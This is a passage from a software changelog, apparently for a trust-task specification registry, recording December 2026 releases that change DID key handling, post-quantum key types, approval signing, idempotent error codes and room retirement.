Adds keys/_shared 0.6: key type mlkem1024p384 (JOSE HPKE-10-KE, KEM
  MLKEM1024-P384, 0x0051; 32-byte seed, 1,665-byte public key) and CONVENTIONS
  section 11, which publishes it in a DID document as an AKP JWK in a JsonWebKey
  method under keyAgreement only. No multicodec exists and none is proposed. The
  identifier follows draft-ietf-jose-hpke-pq-pqt and is versioned by alg.
  Additive; consumers still pin 0.5. Bindings regenerated in all four libraries.

- Approvers sign for authentication (auth/oob/grant 0.5, respond 0.5, approve-response 0.8, task-consent/decision 0.3, vault/sign-trust-task 0.4) (#1652)

* spec: approval documents are signed for authentication (auth/oob/grant 0.5, respond 0.5, approve-response 0.8, task-consent/decision 0.3, vault/sign-trust-task 0.4)

  An approver whose identity separates its keys by role (a VTI service DID
  at key assurance level 2 or 3) lists only its attestation keys under
  assertionMethod. Those keys sign only attestation artefacts, and Trust
  Task documents are signed with the operational key, under authentication
  alone (VTI-KEY-081, VTI-KEY-087, VTI-VTA-009). The sign-in grant, the
  step-up approve-response and the task-consent decision all required an
  assertionMethod proof, so such an approver could not sign in to a
  community, enrol a device, answer a step-up or approve a parked task.

  This follows the change claim 0.4 and prove 0.6 made for the service's
  step 1 and step 2 (#1595), on the approver's side:

  - auth/oob/grant 0.5: the member's decision is signed for
    authentication by a key the issuer lists under authentication, and the
    service verifies it against that relationship. The payload is 0.4's.
    Consumer item 6.1 now excludes the approval tasks from delegated
    signing by name, in every version, because the proof purpose no longer
    separates a member's own decision from a document a starter key signs.
  - auth/oob/respond 0.5: carries grant 0.5 only, verified under
    authentication. Payloads and error codes are 0.4's.
  - auth/step-up/approve-response 0.8: the approver's proof (didSigned,
    approverSigned, every denial) is made for authentication. A delegated
    key is still never the approver's; that was never decided by purpose.
  - task-consent/decision 0.3: the decision's proof is made for
    authentication; notAnApprover still refuses a delegated key.
  - vault/sign-trust-task 0.4: the closed list of types signed for
    assertionMethod names versions (grant 0.1-0.4, approve-response
    0.1-0.7, decision 0.1-0.2, confirm/response 0.1); later versions are
    signed for authentication. 0.3 signed every version of those tasks
    for assertionMethod, which the new versions' consumers refuse, and
    omitted auth/oob/grant, whose 0.1-0.4 require assertionMethod.

  None declares extends: the relationship a proof is checked against is
  part of what a consumer checks. Every predecessor remains published, and
  a consumer may accept both. All five target framework 0.7.0.
  confirm/response is retired and gets no new version.

  The auth/oob CONVENTIONS section 5 rule 4 records the change. Text
  references were moved with fix-stale-references, except where the
  referencing text is about assertionMethod or names a value a conforming
  implementation emits: the inline step-up next steps that name
  approve-response/0.7 in expects, and the delegated-key exclusions of
  auth/authenticate 0.5 and auth/signing-key/enroll 0.4. Those are in the
  stale-references allowlist with the reason; they move with each spec's
  next version.

  Bindings regenerated in all four languages.

- **vtc/members/role/set**: 0.2 lands a demotion while the credential signer is unavailable, its role credential pending (#1650)

Under 0.1 the response carries `roleVac` whenever the subject has a member
  record and the role changed, so a community that signs through a separate
  signer (a level-2 VTC and its VTA) cannot complete any role change while that
  signer is down, demotions included: the administrator being removed keeps
  their authority for the length of the outage.

  0.2 adds `roleVacState` (`issued` | `pending`) to the response. A demotion
  (defined: confers nothing, and withdraws administrative authority or moves to
  `member`) is written at once; if the credential cannot be issued the
  community records that it is owed, answers `pending`, and issues it at the
  role the subject then holds when the signer returns, delivering it over
  credential-exchange/issue. Every other move obtains its credential before
  anything is written and is refused with the standard `unavailable` code,
  writing nothing and leaving a bound step-up unspent. A community never signs
  with another key to avoid either answer.

  The request and the error codes are 0.1's. References to role/set 0.1 items
  10 and 14 in admit, admin-remove and self-remove move to 0.2, whose items
  keep those numbers. Bindings regenerated (TS, Go, Dart, Rust).

- **vtc/elections**: Show/0.7 and list/0.6 tell administrators whether the ballot box is answering (#1649)

A community that could not reach an election's ballot box, or whose ballot box
  had lost the election, could say so only in its own logs and action list: the
  election read as registered or voting throughout, and an administrator opening
  it had no sign that its board was not being kept (VTI-VOT-051).

  vtc/elections/show/0.7 adds `ballotBox` to the response, for a caller holding
  vtc.elections.manage only: when the ballot box last answered a request about
  the election, the current outage (since, how many requests, the last error),
  when it first answered that it holds no such election, when the community last
  asked before voting opened, and under `attention` whether and why the community
  holds that it needs an administrator (registrationUnanswered,
  registrationRefused, unreachable, electionUnknown). Conformance items 9 and 10
  say what it carries and when; item 10 also says that a community never
  re-registers a lost election once voting has opened or a board head was kept
  (VTI-VOT-050).

  vtc/elections/list/0.6 adds `ballotBoxAttention` to each item, for the same
  callers, with the same reason show carries.

  Requests, error codes and every other member are unchanged; both declare
  `extends` on the previous version and target framework 0.7.0.

## 0.32.3 — 2026-12-20


### Added

- **vta/contexts/secrets**: Change notice and adoption for keys held outside the VTA (#1647)

An agent custodies the keys of DIDs that other parties operate: a mediator,
  a community node, a witness each holds working copies of its DID's
  operational and messaging keys, fetched with vta/contexts/secrets. When the
  agent changed those keys nothing told the holder, and a raise of a
  mediator's DID removed the keys it decrypted with in the same entry that
  published the new ones.

  These tasks carry the holder's side of a make-before-break change, in the
  order deliver, acknowledge, publish beside the old, switch, remove after the
  cache horizon (VTI-KEY-226 to VTI-KEY-229, VTI-VTA-063; trustoverip/
  dtgwg-vti-spec#202):

  - vta/contexts/secrets/1.1: the pull, with each key's state (staged,
    active, retiring + holdUntil), bundleVersion and bundleDigest; staged and
    retiring keys go to the DID's holder of record only. 1.0 is unchanged.
  - vta/contexts/secrets/changed/0.1: one-way notice from the key owner to
    the holder's own agent credential (never the DID being changed): phase
    deliver | switch | retire, key-id lists, holdUntil, adoptBefore, urgent,
    and one possession challenge per new key (a nonce to sign, or a value
    sealed with HPKE to a key-agreement key). No key material; confers no
    authority.
  - vta/contexts/secrets/adopted/0.1: the holder's signed acknowledgement
    (loaded | switched | retired) with the digest of the bundle loaded and a
    proof per challenge; it gates the change's next step. Error codes
    unknownChange, notHolderOfRecord, proofFailed, phaseOutOfOrder,
    bundleMismatch.

  The sealed-challenge proof for key-agreement keys is marked as the current
  proposal; the design leaves it open.

  Bindings regenerated in all four languages.



### Specifications

- DID members admit 8,192 characters and DID URLs 16,384, for post-quantum did:peer clients (#1648)

Raises the registry's DID bound (#1541) from 4,096 to 8,192 characters, and
  the DID URL bound from 8,192 to 16,384. A post-quantum client did:peer:2
  carrying Ed25519, X25519, ML-DSA-65 and ML-KEM-1024 keys and a DIDComm
  service (didcomm/v2;env=pq-hybrid) is about 5,100 characters at the
  longest; with ML-DSA-87, an X-Wing (MLKEM768-X25519) TSP key and a TSP
  service it is about 7,740. 4,096 refuses both; 8,192 admits the longest with
  about 450 to spare. A DID URL is a DID and a fragment, so its bound doubles
  too.

  CONTRIBUTING-SPECS.md "DID and DID URL members" states the new bounds, the
  did:peer:2 arithmetic behind them, and why a did:key-only member (a session
  key) may keep a smaller bound.

  Published versions are not edited. As #1541 and its family PRs did, each
  family adopts the bound in a new version that extends its predecessor (a
  loosened bound is an extension), and a family whose DID is a _shared
  definition raises it in a new _shared version that its tasks re-pin.
  Every new version is the latest of its slug and targets framework 0.7.0.

  New _shared versions: auth/_shared 0.5, auth/step-up/approver/_shared 0.3,
  git-ns/_shared 0.8, hcp/_shared 0.4, messaging/mux/_shared 0.3 (MuxDid
  8,192, proof verificationMethod 16,384), rooms/_shared 0.5.

  New task versions carrying the bound directly: acl/lift-revocation 0.2;
  auth/authenticate 0.5 (principal; sessionKey stays 4,096, a did:key),
  auth/oob/prove 0.7, auth/oob/redeem 0.6, auth/revoke-session 0.4,
  auth/signing-key/authorize 0.3 and enroll 0.4,
  auth/step-up/approver attest 0.3, invite 0.4, list 0.3, redeem/start 0.3,
  revoke 0.3; did-management/account/register 0.3; hcp/grants/fetch-request
  0.3; keys/sign-document 0.6; persona binding/get 1.2, binding/set 1.2,
  contact/put 1.4, disclosure/history 1.2, disclosure/preview 1.2,
  local/binding/set 1.2, profile/compose 1.3; rooms/keys act 0.14, changed
  0.3, label 0.3, list 0.5, profile/read 0.3, profile/write 0.3, read 0.5,
  read-marker/moved 0.3, read-marker/set 0.3, watch 0.4; rooms/owner
  group/add 0.5, group/create 0.3, group/remove 0.6, group/renew 0.4, retire
  0.2, revoke 0.3; vta/dids attest 0.2, get 0.3, resolve 0.3.

  New task versions that only re-pin a raised _shared: auth/signing-key/list
  0.3, auth/step-up/approver enroll 0.3 and redeem/finish 0.3; every latest
  git-ns task (account/list 0.4, activity/list 0.5, bridge/job 0.9,
  bridge/job/list 0.6, drift/resolve 0.6, namespace/list 0.4,
  namespace/reseat 0.6, projection/show 0.5, repo adopt 0.5, archive 0.5,
  create 0.6, list 0.4, transfer 0.5, right break-glass 0.4,
  break-glass-notice 0.4, grant 0.6, issued-by-departed 0.5, list 0.5, ratify
  0.4, revoke 0.6, view 0.8); hcp/management-client get, removal-notice and
  set 0.3; every messaging/mux task 0.3; rooms/keys/browse 0.8.

  maxDocumentBytes rises where the longest DIDs no longer fit: mux
  admin-list and connections responses and attach, event and grant requests
  8 MiB -> 16 MiB; did-management/account/register request 96 KiB -> 128 KiB;
  vta/dids/resolve request 32 KiB -> 64 KiB. keys/sign-document 0.6 restates
  its "Signer DID length" section and its 8,193-character invalid example.

  Bindings regenerated in all four languages.

- **vta/dids**: Keys held outside the VTA — key owner, holder of record, deliver first, overlap, offline last-key revoke (#1646)

A VTA mints and custodies the keys of identities it does not operate (a
  mediator, a community node, a witness, a registry), each of which signs and
  decrypts with its own copy. The conventions assumed the VTA was that party.
  On a staging deployment a raise of the VTA's own mediator removed, in the
  entry publishing the new keys, the key-agreement keys the mediator decrypted
  with, and the VTA, reaching the world through it, could not deliver the fix.

  vta/dids/_shared/0.6 (CONVENTIONS.md, extending 0.5; schemas stay at 0.5):

  - §22 (new): one key owner per identity, the only party that publishes key
    changes (vta/dids:notOwner); holders of record, evidenced by any delivery or
    export of the identity's keys; deliver, publish beside the old, switch,
    remove; online revocation must leave the holder another key per role and
    relationship, the last key only offline (VTI-KEY-182 carve-out); no online
    change strands the VTA's own transport; the interim refusal with an audited
    acknowledgeHolderBreak; advertisements stay servable.
  - §3.5 item 2: a raise retires replaced keys with overlap and carries
    post-quantum key-agreement keys, resolving the contradiction with
    VTI-KEY-147 in favour of overlap.
  - §10.2 gains phase 0 (deliver); §10.3 messaging names the holder; §21.7 item
    1 admits two changes where a held key is retired.
  - §17: heldElsewhere, wouldStrandTransport, lastKeyOfRole, notOwner,
    holderNotConfirmed, capabilityStranded (and a YAML line-join fixed).

  New versions, none declaring extends (a consumer of the earlier version would
  act without the holder gate): vta/dids/upgrade/1.5, keys/retire/1.5,
  keys/revoke/1.5, posture/set/1.1, and vta/webvh/dids/rotate-keys/1.1,
  update/1.5 (with vta/webvh:heldElsewhere and vta/webvh:wouldStrandTransport).
  All but revoke add acknowledgeHolderBreak; revoke adds no override.

  Requirements cited are proposed in trustoverip/dtgwg-vti-spec#202
  (VTI-KEY-226 – VTI-KEY-233, VTI-VTA-063, VTI-VTA-064). Stale prose
  references moved by fix-stale-references; methods/list 0.1's sample
  allowlisted. Bindings regenerated in all four languages.

- **vta/dids/attest**: Admit a DID-qualified sign-attestation grant on an initiator entry (VTI-ACL-111) (#1642)

* spec(vta/dids/attest): admit a DID-qualified sign-attestation grant on an initiator entry (VTI-ACL-111)

  The Authorization section limited the explicit, DID-qualified
  `sign-attestation` grant to an `application` entry and placed the
  capability in no role's ceiling but `application`'s and
  `administrator`'s. dtgwg-vti-spec#200 adds VTI-ACL-111 and VTI-ACL-112
  and revises Appendix C.2 so the grant may sit on an `initiator` entry as
  well: a node's service process often needs both its seal and powers only
  `initiator` carries (minting its rooms' keys, writing their credentials
  and secrets to the vault) on its one entry at its agent.

  The section now names `initiator` and `application`, cites VTI-ACL-111
  for the qualified grant and VTI-ACL-112 for the writer rule, and the
  "outside §7" note and the own-identity rationale say the same. A grant
  to a `reader` or `monitor` entry, or an unqualified grant, is still
  refused when written (VTI-ACL-031).

  Prose only, made in place: the version is `draft`, and SPEC §5.2 and
  CONTRIBUTING-SPECS.md require an editorial change to a draft's prose to
  be made within the existing version. No schema, front matter or error
  code changes; the bundle carries no prose, so its digest is unchanged.

  Depends on dtgwg-vti-spec#200.

## 0.32.2 — 2026-12-18


### Specifications

- **vtc/rooms/community/remove**: Single-administrator mode brings a removal forward on the requester's step-up (VTI-APV-025) (#1640)

* spec(vtc/rooms/community/remove): single-administrator mode brings a removal forward on the requester's step-up (VTI-APV-025)

  VTI-APV-025 is amended (trustoverip/dtgwg-vti-spec#198) so that, in
  single-administrator mode (VTI-APV-022), the requester's re-authentication
  bound to the operation (VTI-APV-015) stands in for the second party's consent
  to bring a community room's purge forward, and to lower the community's
  stated minimum. The waived consent is audited at the highest severity, and
  notices to (and cancellation by) the other eligible parties still apply.
  Communities with several administrators keep second-party consent.

  Edited in place: these versions merged in #1639 after the last release
  (trust-tasks-rs-v0.48.0) and are draft, so they have reached no library
  (CONTRIBUTING-SPECS, check-published-schemas).

  - remove/0.2: an expedited removal in single-administrator mode is brought
    forward on the requester's bound step-up (refused with the community's
    step-up refusal without one), recorded `expeditedUnder`
    `singleAdministratorMode`, audited at the highest severity, and announced as
    every expedited removal is. `graceBelowMinimum` remains for a community
    whose policy offers no expedited removal, or, outside the mode, with no
    other eligible party.
  - removal/settings/update/0.1: in single-administrator mode a lowering is put
    in force at once on the requester's bound step-up, audited at the highest
    severity; `pendingMinimum` remains for an unagreed lowering outside the mode.
  - removal/settings/show/0.1: `singleAdministratorMode` and the examples
    describe the new behaviour.
  - vtc/_shared/0.9: RemovalSchedule gains optional `expeditedUnder`
    (`agreement` | `singleAdministratorMode`); PendingMinimum's description.

- **vtc/rooms/community/remove**: 0.2 states a minimum delay and retires the room through its VTA (#1639)

* spec(vtc/rooms/community/remove): 0.2 states a minimum delay and retires the room through its VTA

  vtc/rooms/community/remove/0.1 purged at the requester's grace period,
  0 included, told no other administrator, stopped serving the room's
  identifier log and asked the VTA to delete the identity. That conflicts
  with VTI-APV-025 (a stated minimum delay, announced to and cancellable by
  every other eligible administrator), VTI-KEY-064 (deactivate, never
  retire by ceasing to publish) and VTI-VTA-021 (retire through the owner's
  VTA with rooms/owner/retire).

  - vtc/rooms/community/remove/0.2: the community states a minimum grace
    period (0 allowed, 7+ recommended) and a default. At or above the
    minimum a removal is scheduled on the requester's authority and may be
    rescheduled later freely, earlier down to the minimum counted from its
    first request. Below it, down to at once, is an expedited removal: the
    room is scheduled at the minimum and bringing it forward is parked as an
    approval action for another eligible administrator; single-administrator
    mode never shortens the minimum and is refused with the new code
    graceBelowMinimum. Every other eligible administrator is told on every
    schedule, reschedule and expedited removal. The purge retires the room
    through rooms/owner/retire first, records the outcome without holding
    the purge on it, keeps serving the log (appending a serverless
    logEntry), then deletes content; the community keeps renewing its own
    authority until the retirement is recorded.
  - vtc/rooms/community/removal/settings/{show,update}/0.1: read and change
    the minimum and default. Raising takes effect at once; a lowering
    nobody else agreed to takes effect only once the old minimum has run.
  - vtc/rooms/community/removal/cancel/0.2: any eligible administrator
    cancels; closes the notice and any open expedited request.
  - vtc/_shared/0.9 community-room: RemovalSettings, PendingMinimum,
    RemovalSchedule, RoomRetirement, RoomStatusV2, CommunityRoomV4.
  - vtc/rooms/community/get/0.7, list/0.5: response moves to CommunityRoomV4.
  - Prose links in five released drafts moved to the new versions by
    npm run fix-stale-references.

- **rooms**: Rooms/owner/retire/0.1 — the room's owner retires the room (#1638)

Ending a room is a room operation, not an identifier operation. Until now
  the only way to end a room's identifier was for the key holder's
  administrator to delete the DID, which ends nothing at the room's hosts,
  leaves the published log resolving as live or not at all, and leaves every
  agent that held the room retrying it.

  rooms/owner/retire/0.1 (new): the room's owner asks their key holder, under
  the room's own `admin` chain and its signing key as for rooms/owner/revoke,
  to end the room for good, in an order that leaves nothing half-ended:

  - record the retirement first, and act for the room in no other way from
    then on, so no credential postdates the final list;
  - sign and keep the room's final revocation list (one `room` withdrawal)
    and deliver it to every host before the identifier stops listing the key
    that verifies it;
  - deactivate the identifier as its method defines (for did:webvh a final
    log entry with `deactivated: true`), publishing it through a hosting
    service or returning it for a serverless log, whose server keeps serving
    the log as a tombstone rather than removing it;
  - end collection, watches and group state, treating the deactivated
    identifier as an answer rather than a failure to retry;
  - destroy every key held for the room, only after everything that needs
    one is kept.

  Repeats answer from the retirement record and sign nothing. Bulk
  retirement by one caller is a security signal the recipient surfaces.
  Error codes: noSigningKey, noAuthority, notDeactivatable.

- **vtc/community/requested-attributes**: 0.2 states required on every requested attribute (#1637)

vtc/_shared 0.1 defaulted RequestedAttribute.required to true. Which
  attributes a community requires is an admission rule it chooses, a
  governance value (SPEC §6.6 rule 5, decided on dtgwg-trust-tasks-spec#39).
  vtc/_shared 0.8 requires it with no default; update and show 0.2 use it.
  The 0.1 default is frozen as superseded; no default is pending any more.

  Refs trustoverip/dtgwg-trust-tasks-spec#39

- **vta/contexts/update**: 1.1 requires a context policy to state exportAllowed (#1635)

vta/_shared 0.1 defaulted ContextPolicy.exportAllowed to true, so a policy
  silent on export permitted it. Whether a context's contents may leave it is
  a governance value (SPEC §6.6 rule 5, decided on dtgwg-trust-tasks-spec#39).
  vta/_shared 0.13 requires it with no default and bounds the policy's arrays;
  update 1.1 takes its policy from 0.13.

  The governance-defaults lint gains a reviewed `governance: true` entry for a
  governance value whose name is too common for governanceMembers; 0.1's
  default is frozen. PolicyModule.enabled is recorded as not governance.

  Refs trustoverip/dtgwg-trust-tasks-spec#39

- **auth/oob**: Sign the step 1 and step 2 responses for authentication (claim 0.4, prove 0.6) (#1595)

The service's claim and prove responses were signed for assertionMethod.
  A service whose identity separates its keys by role (VTI key assurance
  level 2 or 3) holds no assertionMethod key in the process that answers
  sign-in: its attestation key is held by its agent, which signs with it
  only an artefact third parties rely on in their own right. Such a
  service could not answer sign-in at all.

  auth/oob/claim 0.4 and auth/oob/prove 0.6:
  - the service signs step 1 and step 2 with a key its DID document lists
    under authentication, for authentication, addressed to the lock key;
  - the approver verifies them against authentication, and checks that
    the response is addressed to its lock key and answers its own claim
    or prove (recipient and threadId);
  - prove 0.6 states that step 2 is evidence to the approver alone:
    identifiedAs is no attestation that the identity is a member, and a
    party relying on the grant relies on the grant's proof and on
    contextDigest, which covers step 2 as signed, proof included.

  Payloads and every response member are unchanged. Neither version
  declares extends: the relationship the response's proof is checked
  against is part of what a consumer checks. claim 0.3 and prove 0.5
  remain published; a service that can still sign for assertionMethod
  may serve them beside the new versions.

  CONVENTIONS.md section 5 rule 4 records the change and why, and its
  task table links the new versions. grant 0.4, identify 0.2 and
  provision/vta/claim 0.1 keep naming the versions they were written
  against; their entries in the stale-references allowlist say why
  (grant 0.4's contextDigest is over whichever step 2 was sent, and
  respond checks it against the stored digest, so nothing it computes
  or checks moves). Both new versions target framework 0.7.0.

  Bindings regenerated in all four languages.

## 0.32.1 — 2026-12-17


### Added

- **terms**: Add the terms/* agreement family, understanding/exchange and the proof-of-understanding ceremony (#904)

* feat(understanding): add the proof-of-understanding trust task family

  Three draft tasks and a shared schema under `understanding/*`, category
  `consent`, by which a joining party and a host reach a bilateral,
  MyTerms-style agreement whose shape is IEEE Std 7012-2025 clause 5:

  - `understanding/offer` — the joining party asks to begin an engagement;
    the host answers with a resolvable, versioned, hash-pinned `termsRef`
    (`uri`, `version`, `digestMultibase`). Where the host's DID document
    carries a `GovernanceFramework` service (VTI-KEY-052), the offer MUST
    name the same document.
  - `understanding/exchange` — the joining party answers comprehension
    questions drawn from the offered terms and the host records whether
    the answers show understanding. This gate is this framework's own; it
    is not required or addressed by 7012, whose own approach is a small
    roster (4.1).
  - `understanding/seal` — the joining party proposes an agreement
    grounded in a passed exchange; the host accepts, counters with a
    single alternative from the same roster, or refuses (7012 5.3.1 a–c),
    with no negotiation beyond that single choice (5.2.2). Acceptance is
    bound to the accepted request by id and task digest (SPEC 4.9.3) so a
    relationship credential or VAC can cite it; the accepted request's id
    serves as 5.2.3's contract identifier.

  Both `exchange` and `seal` bind the request's `issuer` to the party the
  cited offer or exchange response was addressed to (`issuerMismatch`):
  thread and document ids are correlation handles, not secrets, so without
  the binding a third party could answer or seal against someone else's
  offer and the host's record would name that party.

  Departures from 7012 are stated in `seal`'s Relationship section rather
  than left implicit: the handshake is extended to any two parties (7012
  fixes an individual as first party and an entity as second, 5.4.3); a
  host may point at a roster it authored itself rather than the neutral
  registrar 4.2 assumes; recording is a SHOULD rather than 7012's shall
  (5.2.4, 5.3.1, 5.4.4); and no location member is carried (5.4.4).



### Specifications

- **provision/vta/redeem**: 0.2 answers not-yet with a next step and 'Not mine' with a response (#1626)

0.1 answered a poll before the hand-over with the error pending, and the
  person's refusal with the error rejected. 0.2 answers a held poll with a
  trust-task-next-step naming this task (continuation resubmit, hint a
  PendingHint carrying state and holdExpiresAt as an RFC 3339 instant) and a
  refusal with a second, signed response shape { handle, state: rejected }.
  provision/vta/claim 0.1 keeps naming redeem 0.1, with an allowlist reason.

  Refs trustoverip/dtgwg-trust-tasks-spec#36
  Refs trustoverip/dtgwg-trust-tasks-spec#37

- **vtc/directory/card/publish**: 0.2 answers missing registry consent with a next step (#1632)

0.1 answered a member who had not yet consented to registry publication
  with the error consentRequired. The member can give that consent through
  vtc/members/registry-consent, so 0.2 answers with a trust-task-next-step
  naming that task (continuation resubmit) and drops the code.

  Refs trustoverip/dtgwg-trust-tasks-spec#36

- **credential-exchange/query**: 0.2 answers a consent hold with a next step (#1631)

* spec(credential-exchange/query): 0.2 answers a consent hold with a next step

  0.1 answered a query held for the holder's consent with consentRequired,
  an error whose own meaning said it was not a failure. 0.2 answers with a
  trust-task-next-step, continuation proceed, naming credential-exchange/
  present/0.2 as the continuation the holder will send on the thread, and
  adds a complete request example.

  Refs trustoverip/dtgwg-trust-tasks-spec#36

- **persona/disclosure/present**: 1.1 answers a step-up hold with a next step (#1630)

1.0 refused a presentation needing an approval it did not hold with the
  error stepUpRequired. 1.1 answers with a trust-task-next-step carrying an
  inline auth/step-up/approve-request/0.7 bound to the previewId, still
  without consuming the preview, drops the code, and adds complete examples.

  Refs trustoverip/dtgwg-trust-tasks-spec#36

- **did-management/agent-name**: Remove and update 0.2 answer a step-up hold with a next step (#1629)

0.1 answered a request that lacked operator step-up with the error
  stepUpRequired. 0.2 of each answers with a trust-task-next-step carrying an
  inline auth/step-up/approve-request/0.7 bound to the request, as vta/dids
  does, drops the code, and gives Security & Privacy the four sub-headings.

  Refs trustoverip/dtgwg-trust-tasks-spec#36

- **vta/credentials/issue**: 0.3 answers a step-up hold with a next step (#1628)

0.2 refused a request that lacked operator step-up with the error
  stepUpRequired. 0.3 answers with a trust-task-next-step carrying an inline
  auth/step-up/approve-request/0.7 bound to the request, as vta/dids does,
  checks scopeEmpty and validityTooLong first, fixes the 0.1 Type URIs its
  examples and producer item carried, and gives Security & Privacy its four
  sub-headings.

  Refs trustoverip/dtgwg-trust-tasks-spec#36

- **vault**: Proxy-login, release and sign-trust-task 0.3 answer a step-up hold with a next step (#1627)

* spec(vault): proxy-login, release and sign-trust-task 0.3 answer a step-up hold with a next step

  0.2 answered a request its policy held for a step-up with the error
  stepUpRequired, carrying a StepUpChallenge in details. 0.3 answers with a
  trust-task-next-step naming the task itself (continuation resubmit) whose
  hint is the same StepUpChallenge; the producer resubmits with stepUpProof.
  Adds the missing request and response examples, fixes sign-trust-task's
  response example type, and gives sign-trust-task the four Security &
  Privacy sub-headings.

  Refs trustoverip/dtgwg-trust-tasks-spec#36

- **auth/oob/redeem**: 0.5 answers not-yet with a next step and a decline with a response (#1625)

0.4 answered a poll before approval with the error pending, and a declined
  or cancelled request with the error declined. The first is a hold, the
  second the exchange's decision. 0.5 answers a held poll with a
  trust-task-next-step naming this task (continuation resubmit, hint a
  PendingHint carrying state and matchNumber) and a declined or cancelled
  request with a third response shape, { state }. Both codes are dropped.

  Refs trustoverip/dtgwg-trust-tasks-spec#36
  Refs trustoverip/dtgwg-trust-tasks-spec#37

- **vrc/relationships/propose**: 0.2 answers a decline as accept false, not an error (#1624)

* spec(vrc/relationships/propose): 0.2 answers a decline as accept false, not an error

  0.1 reported the counterparty's decline as the error declined. Whether to
  enter the relationship is the decision the task exists to produce, so 0.2
  drops the code; accept is true or false, relationshipDid is required only on
  acceptance, and a decline may carry a short reason. Adds examples and the
  four Security & Privacy sub-headings.

  Refs trustoverip/dtgwg-trust-tasks-spec#37

- **vtc/relationships/request**: 0.3 answers a decline as decision declined, not an error (#1623)

* spec(vtc/relationships/request): 0.3 answers a decline as decision declined, not an error

  0.2 reported the issuing member's decline as the error declined. Whether to
  vouch for the requester is the decision the task exists to produce, so 0.3
  drops the code; the response gains a required decision, vrc is required
  only when issued, and a decline may carry a short reason. Adds request and
  response examples.

  Refs trustoverip/dtgwg-trust-tasks-spec#37

- **vetting/request**: 0.2 answers a vetter's decline as decision declined, not an error (#1622)

* spec(vetting/request): 0.2 answers a vetter's decline as decision declined, not an error

  0.1 reported the vetter's choice not to take a request as the error
  declined. The choice is the decision the task exists to produce, so 0.2
  drops the code; the response gains a required decision, and requestId is
  required only when the request is accepted. The errors that say a request
  could not be considered stay.

  Refs trustoverip/dtgwg-trust-tasks-spec#37

- **vtc/groups/join**: 0.2 answers a policy refusal as outcome refused, not an error (#1621)

* spec(vtc/groups/join): 0.2 answers a policy refusal as outcome refused, not an error

  0.1 reported the groups policy's refusal of an open-group join as the error
  policyRefused. The refusal is the decision the task exists to produce, so
  0.2 drops the code and adds refused to outcome, with an example.

  Refs trustoverip/dtgwg-trust-tasks-spec#37

- **vtc/groups/leave**: 0.2 succeeds on a repeat opt-out and reports changed (#1620)

0.1 refused a repeat opt-out of a dynamic group with alreadyOptedOut. 0.2
  drops the code, answers optedOut with changed: false, adds a required changed
  to the response, and fixes the request examples' type. Leaving a static group
  one is not in stays notInGroup.

  Refs trustoverip/dtgwg-trust-tasks-spec#38

- **vault/credentials/delete**: 0.2 succeeds on a repeat of the default path and reports changed (#1619)

0.1 refused a repeat default-path delete with alreadyDeleted while force was
  already idempotent. 0.2 drops the code, adds a required changed, keeps the
  original graceUntil on a repeat, and fixes the request example's type.

  Refs trustoverip/dtgwg-trust-tasks-spec#38

- **did-management/did/delete**: 0.2 succeeds on an already-deleted slot and reports changed (#1618)

* spec(did-management/did/delete): 0.2 succeeds on an already-deleted slot and reports changed

  0.1 refused a repeat delete with alreadyDeleted. 0.2 drops the code, adds a
  required changed to the response, and forbids moving deletedAt on a repeat,
  which would extend the recovery window.

  Refs trustoverip/dtgwg-trust-tasks-spec#38

- **device/disable**: 0.2 answers a repeat with success and changed, never alreadyDisabled (#1617)

* spec(device/disable): 0.2 answers a repeat with success and changed, never alreadyDisabled

  0.1 said a retry returns the original disabledAt and also declared
  alreadyDisabled for it. 0.2 drops the code, adds a required changed to the
  response, forbids a second sync event, and gives complete examples.

  Refs trustoverip/dtgwg-trust-tasks-spec#38

- **governance/capability/enable**: 0.2 succeeds on a repeat of what is enabled and reports changed (#1616)

* spec(governance/capability/enable): 0.2 succeeds on a repeat of what is enabled and reports changed

  0.1 refused any request for an enabled capability with alreadyEnabled. 0.2
  succeeds with changed: false when the request names exactly what is
  enabled, keeps alreadyEnabled for a capability enabled differently (this
  task does not reconfigure), states consumer conformance, and gives complete
  example documents.

  Refs trustoverip/dtgwg-trust-tasks-spec#38

- **vtc/endorsements/revoke**: 0.2 succeeds on an already-revoked endorsement and reports changed (#1615)

* spec(vtc/endorsements/revoke): 0.2 succeeds on an already-revoked endorsement and reports changed

  0.1 refused a repeat with alreadyRevoked. 0.2 drops the code, returns the
  receipt of the revocation that took effect with a required changed, and adds
  request and response examples. RevocationReceipt's description in
  credentials/_shared 0.1 and 0.2, which required alreadyRevoked registry-wide,
  now defers to each family's specification and the idempotency rule.

  Refs trustoverip/dtgwg-trust-tasks-spec#38

- **vta/credentials/revoke**: 0.2 succeeds on an already-revoked credential and reports changed (#1614)

* spec(vta/credentials/revoke): 0.2 succeeds on an already-revoked credential and reports changed

  0.1 refused a repeat revocation with alreadyRevoked. Under the framework's
  idempotency rule a setting operation whose target already holds the state
  succeeds; 0.2 drops the code, adds a required changed to the response, and
  reports the original revokedAt when nothing changed.

  Refs trustoverip/dtgwg-trust-tasks-spec#38

- **auth/step-up/approve-request**: 0.7 reports a user's decline as a refusal, not an error (#1613)

* spec(auth/step-up/approve-request): 0.7 reports a user's decline as a refusal, not an error

  0.6 declared userDeclined, an error response for a request the user reviewed
  and refused. SPEC §8 puts a decision in the success response, so 0.7 drops
  the code: an immediate decline is the acknowledgement's status: refused, a
  later one an approve-response with decision: denied. 0.7 declares maxItems
  on accepts (implied by its three unique values) and no extends, since it
  removes a code. Neutral references move to 0.7; four that describe 0.5's
  inline error form keep 0.5 with an allowlist reason.

  Refs trustoverip/dtgwg-trust-tasks-spec#37

- **acl**: Make acl/update conditional on the entry's version (#1596)

An amendment is usually computed from a read, and where one member carries
  several independent things (a capabilities list holding both a narrowing and
  resource-qualified grants) the producer restates what it is not changing.
  Nothing tied the write to the state that was read, so a change made in
  between was silently undone and re-written under the amending party's name:
  a grant removed as a compromise response could come back under another
  administrator's name. The same race exists for act and approve scopes.

  - acl/_shared 0.4: AclEntry gains `version`, REQUIRED, assigned by the
    maintainer on every write by any task and never reused for a subject
    (CONVENTIONS §13). It also bounds the four request-side lists 0.3 left
    unbounded, as the bounds rule asks of a new version.
  - acl/update 0.5 (framework 0.7.0): optional `expectedVersion`; on mismatch
    `acl/update:versionConflict`, nothing written, details carrying the
    current version and entry (the vta/app-state/put pattern). Producers
    computing an amendment from a read SHOULD send it. No `extends`: a 0.4
    consumer would ignore the precondition and write unconditionally.
  - acl/show 0.4 and acl/list 0.5 (framework 0.7.0): return AclEntry 0.4, so a
    reader can name the version it read.
  - Stale references moved to the new versions; auth/oob/redeem/0.4 keeps
